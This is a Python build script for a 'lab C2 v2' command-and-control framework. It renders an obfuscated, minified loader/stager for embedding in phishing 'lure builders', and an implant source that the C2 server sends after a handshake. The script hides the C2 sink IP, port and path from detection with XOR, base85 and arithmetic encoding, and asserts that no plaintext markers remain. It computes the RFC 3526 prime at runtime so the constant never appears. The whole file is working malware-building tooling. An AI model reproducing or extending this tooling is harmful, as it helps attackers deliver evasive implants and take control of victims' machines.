#!/usr/bin/env python3
"""Render the lab C2 v2 pieces from their templates. Pure text processing: nothing rendered here is executed
on this host.

    python3 -I render.py [--conf c2conf.json] [--out out]
        out/stager.py   the LOADER (loader.py.in), minified, ends with "\\nM('"; every lure builder embeds this file
                        (name kept so the builders stay unchanged). Launchers append "<tok>', '<hex chain>')\\n".
        out/loader.py   same bytes (readable name for reviewers)
        out/stage1.json {} (kept for compatibility with lure builders that still read it)
        out/implant.py  the implant source (implant.py.in), embeds the RSA modulus that verifies tasks
        out/implant.bin same bytes = what the C2 sends after a handshake; sha256 pinned in the loader (__IH__)

Needs pub.json (RSA modulus, `c2ctl.py keygen`) and the conf file with dh_pub (`c2ctl.py init`)."""
import argparse
import ast
import base64
import hashlib
import json
import os
import secrets
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
STATE = os.environ.get("ARTEXPOT_STATE") or "/state"      # keys, conf and rendered output live here, never in the repo
TAIL = "M('"
# RFC 3526 group 14 (MODP-2048), generator 2; checked against `openssl genpkey -genparam ... group:modp_2048`
MODP2048 = int(
    "ffffffffffffffffc90fdaa22168c234c4c6628b80dc1cd129024e088a67cc74020bbea63b139b22514a08798e3404dd"
    "ef9519b3cd3a431b302b0a6df25f14374fe1356d6d51c245e485b576625e7ec6f44c42e9a637ed6b0bff5cb6f406b7ed"
    "ee386bfb5a899fa5ae9f24117c4b1fe649286651ece45b3dc2007cb8a163bf0598da48361c55d39a69163fa8fd24cf5f"
    "83655d23dca3ad961c62f356208552bb9ed529077096966d670c354e4abc9804f1746c08ca18217c32905e462e36ce3b"
    "e39e772c180e86039b2783a2ec07a28fb5c55df06f4c52c9de2bcbf6955817183995497cea956ae515d2261898fa0510"
    "15728e5a8aacaa68ffffffffffffffff", 16)


def conf_path(name=None):
    return os.path.join(STATE, name or os.environ.get("C2CONF") or "c2conf.json")


def conf(name=None):
    with open(conf_path(name)) as f:
        c = json.load(f)
    with open(os.path.join(STATE, "pub.json")) as f:
        c["pub"] = json.load(f)
    return c


def _b85int(n, nbytes):
    return repr(base64.b85encode(n.to_bytes(nbytes, "big")).decode())


def _sub(body, rep):
    import re
    left = set(re.findall(r"__[A-Z0-9]+__", body)) - set(rep)
    assert not left, "unreplaced placeholders: %s" % left
    for k, v in rep.items():
        assert k in body, k
        body = body.replace(k, v)
    return body


def _common(c):
    return {}


def _pi_prime():
    """the loader's computation of the RFC 3526 prime, run here once to prove it equals MODP2048"""
    def at(x, s=0, n=1):
        q = (1 << 1950) // x
        while q:
            s += q // n if n % 4 == 1 else -(q // n)
            q //= x * x
            n += 2
        return s
    return (1 << 2048) - (1 << 1984) - 1 + ((((16 * at(5) - 4 * at(239)) >> 32) + 124476) << 64)


def minify(src):
    """ast.unparse output uses 4-space indents and no multi-line strings: re-indent with 1 space per level"""
    out = []
    for line in src.split("\n"):
        n = len(line) - len(line.lstrip(" "))
        assert n % 4 == 0
        out.append(" " * (n // 4) + line[n:])
    m = "\n".join(out)
    assert ast.dump(ast.parse(m)) == ast.dump(ast.parse(src))
    return m


def loader_source(c=None, implant=None):
    c = c or conf()
    implant = implant if implant is not None else implant_source(c).encode()
    assert _pi_prime() == MODP2048
    tpl = open(os.path.join(HERE, "loader.py.in")).read().rstrip("\n")
    body, tail = tpl.rsplit("\n" + TAIL, 1)
    assert tail == "", "template must end with " + TAIL
    S = int(c["dh_pub"], 16)
    assert 1 < S < MODP2048 - 1 and pow(S, (MODP2048 - 1) // 2, MODP2048) == 1, "dh_pub not in the prime-order subgroup"
    pk = secrets.token_bytes(8)
    path = c["path"].encode()
    assert len(path) <= 32
    px = bytes(a ^ b for a, b in zip(path, hashlib.sha256(pk).digest()))
    rep = dict(_common(c), **{
        "__DS__": _b85int(S, 256),
        "__IH__": repr(hashlib.sha256(implant).digest()),
        "__IP__": repr(tuple(int(x) for x in c["sink_ip"].split("."))),
        "__PORT__": "(%d << 8 | %d)" % divmod(int(c["sink_port"]), 256),
        "__PX__": repr(px),
        "__PK__": repr(pk),
        "__LIFE__": str(int(c["life"])),
        "__UA__": repr(c["ua"]),
    })
    src = minify(ast.unparse(ast.parse(_sub(body, rep)))) + "\n" + TAIL
    for bad in (c["sink_ip"], str(c["sink_port"]), c["path"],
                "fullmatch", "[0-9a-f]"):
        assert bad not in src, "plaintext marker in loader: " + bad
    return src


def implant_source(c=None):
    c = c or conf()
    body = open(os.path.join(HERE, "implant.py.in")).read()
    n = int(c["pub"]["n"], 16)
    assert c["pub"]["e"] == 65537 and n.bit_length() == 3072
    src = ast.unparse(ast.parse(_sub(body, dict(_common(c), __POLL__=str(int(c["poll"])), __RN__=repr(c["pub"]["n"])))))
    for bad in (c["sink_ip"], str(c["sink_port"]), c["path"], "fullmatch"):
        assert bad not in src, "plaintext marker in implant: " + bad
    return src + "\n"


def stage1_info():
    return {}


def write_out(outdir=None, c=None):
    c = c or conf()
    outdir = outdir or os.path.join(STATE, c.get("out", "out"))
    os.makedirs(outdir, exist_ok=True)
    imp = implant_source(c)
    with open(os.path.join(outdir, "implant.py"), "w") as f:
        f.write(imp)
    with open(os.path.join(outdir, "implant.bin"), "wb") as f:      # exactly the bytes the C2 sends (hash pinned in the loader)
        f.write(imp.encode())
    src = loader_source(c, imp.encode())
    for name in ("stager.py", "loader.py"):
        with open(os.path.join(outdir, name), "w") as f:
            f.write(src)
    with open(os.path.join(outdir, "stage1.json"), "w") as f:
        json.dump(stage1_info(), f)
    if len(src) > 16000:
        sys.exit("loader unexpectedly large")
    return outdir, len(src), len(imp)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--conf")
    ap.add_argument("--out")
    a = ap.parse_args()
    c = conf(a.conf)
    d, nl, ni = write_out(a.out and os.path.abspath(a.out), c)
    print("%s: loader %d bytes, implant %d bytes (key fp %s, sink %s:%s, life %ss, poll %ss)"
          % (d, nl, ni, c["pub"]["fp"], c["sink_ip"], c["sink_port"], c["life"], c["poll"]))


if __name__ == "__main__":
    main()
